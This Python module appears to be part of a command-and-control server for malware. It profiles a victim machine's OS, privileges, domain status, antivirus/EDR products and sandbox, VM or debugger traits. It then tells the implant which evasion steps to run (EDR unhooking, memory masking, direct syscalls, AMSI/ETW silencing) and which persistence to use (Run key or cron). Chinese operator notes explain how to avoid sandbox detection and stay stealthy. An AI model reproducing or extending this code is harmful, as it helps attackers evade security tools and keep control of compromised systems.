# -*- coding: utf-8 -*-
"""F7 环境画像分类、对抗建议与 REGISTER/ACK 接线。"""
import json

from ..common import secprod


def _bool(v):
    return bool(v) if not isinstance(v, str) else v.strip().lower() in ("1", "true", "yes")


def _num(v):
    try:
        return float(v or 0)
    except (TypeError, ValueError):
        return 0.0


def _os_tags(env):
    tags = []
    osname = str(env.get("os") or "").lower()
    ver = str(env.get("os_version") or "")
    if "win" in osname:
        tags.append("win11" if ver.startswith("10.0.2") else "win10")
    elif "linux" in osname:
        tags.append("linux")
    elif "android" in osname:
        tags.append("android")
    tags.append("admin" if _bool(env.get("is_admin")) else "non_admin")
    domain = str(env.get("domain") or "")
    host = str(env.get("hostname") or "")
    if (_bool(env.get("is_domain")) or _bool(env.get("domain_joined"))
            or (domain and domain.lower() != host.lower())):
        tags.append("domain")
    return tags


def _product_tags(env, tags):
    products = env.get("security_products") if isinstance(env.get("security_products"), list) else []
    procs = env.get("processes") if isinstance(env.get("processes"), list) else []
    if not products and procs:
        products = secprod.match_products(procs)
    for p in products:
        if not isinstance(p, dict):
            continue
        kind = str(p.get("kind") or "av").lower()
        tag = "%s:%s" % ("edr" if kind == "edr" else "av", secprod.product_slug(p.get("name")))
        if tag not in tags:
            tags.append(tag)


def _sandbox_hits(env):
    sand = 0
    uptime = _num(env.get("uptime_s"))
    if 0 < uptime < 600:
        sand += 1
    disk = _num(env.get("disk_free_mb"))
    if 0 < disk < 40 * 1024:
        sand += 1
    cpus = int(_num(env.get("cpu_count")))
    if 0 < cpus <= 2:
        sand += 1
    mem = _num(env.get("mem_mb"))
    if 0 < mem <= 2048:
        sand += 1
    user = env.get("user") if isinstance(env.get("user"), dict) else {}
    low = (str(env.get("hostname") or "") + " " + str(user.get("name") or "")).lower()
    if any(x in low for x in ("sandbox", "malware", "analysis")):
        sand += 2
    return sand


def classify(env):
    env = env if isinstance(env, dict) else {}
    tags = _os_tags(env)
    _product_tags(env, tags)
    vm = env.get("vm") if isinstance(env.get("vm"), dict) else {}
    if _bool(vm.get("is_vm")):
        tags.append("vm")
    dbg = env.get("debugger") if isinstance(env.get("debugger"), dict) else {}
    if _bool(dbg.get("present")):
        tags.append("debugger")
    if _sandbox_hits(env) >= 2:
        tags.append("sandbox")
    user = env.get("user") if isinstance(env.get("user"), dict) else {}
    idle = user.get("idle_s")
    if idle is not None and 0 <= _num(idle) < 60:
        tags.append("user_active")
    return tags


def _risk_for(tags, sandbox, edrs, avs):
    risky_env = "vm" in tags or "debugger" in tags
    if sandbox or risky_env or edrs:
        return "high"
    if avs or "domain" in tags:
        return "medium"
    return "low"


def _ops_for(edrs, avs, risk, sandbox):
    if sandbox:
        return []
    ops = ["unhook", "mask", "pebmask", "syscall"] if edrs else []
    if avs:
        ops += ["amsi", "etw"]
        if risk == "high" and "unhook" not in ops:
            ops.insert(0, "unhook")
    return ops


def _notes_for(tags, edrs, avs, sandbox, ops):
    notes = []
    if sandbox:
        notes.append("沙箱特征：只上报，不落地驻留/不执行重型对抗")
    if edrs:
        notes.append("检测到 EDR：优先用户态轻量脱钩/内存隐藏，谨慎操作")
    if avs:
        notes.append("检测到 AV：补 AMSI/ETW 静音，不默认关闭实时保护")
    if "non_admin" in tags:
        notes.append("非管理员：只建议用户级 Run/Startup，不尝试服务/高权限计划任务")
    if "user_active" in tags:
        notes.append("用户活跃：建议降低轮询频率（联动节律 user_gate）")
    if not ops and not sandbox:
        notes.append("无明显安全产品：最轻上线，不做额外对抗")
    return "；".join(notes) if notes else "按建议轻量运行"


def advise(tags, lang="cs"):
    tags = set(tags or [])
    edrs = [t for t in tags if t.startswith("edr:")]
    avs = [t for t in tags if t.startswith("av:")]
    sandbox = "sandbox" in tags
    risk = _risk_for(tags, sandbox, edrs, avs)
    ops = _ops_for(edrs, avs, risk, sandbox)
    if lang == "apk" or sandbox:
        persist = []
    else:
        persist = ["cron"] if lang == "linux" else ["run"]
    return {"risk": risk, "ops_plan": ops, "persistence": persist,
            "notes": _notes_for(tags, edrs, avs, sandbox, ops)}


def apply_register(sess, body):
    env = body.get("env") if isinstance(body, dict) else None
    if not isinstance(env, dict):
        raw = body.get("env_json") if isinstance(body, dict) else None
        if raw:
            try:
                env = json.loads(raw)
            except Exception:
                env = None
    if not isinstance(env, dict):
        return False
    meta = dict(sess.meta or {})
    tags = classify(env)
    lang = str(env.get("lang") or ("cs" if "win" in str(env.get("os", "")).lower() else "linux")).lower()
    meta["env"] = env
    meta["tags"] = tags
    meta["advice"] = advise(tags, lang)
    sess.meta = meta
    return True


def augment_register_ack(sess, ack):
    try:
        if "adaptive" not in sess.caps():
            return
        advice = (sess.meta or {}).get("advice") or {}
        if isinstance(advice, dict) and isinstance(advice.get("ops_plan"), list):
            ack["ops_plan"] = list(advice["ops_plan"])
            ack["persist_plan"] = list(advice.get("persistence") or [])
    except Exception:
        pass
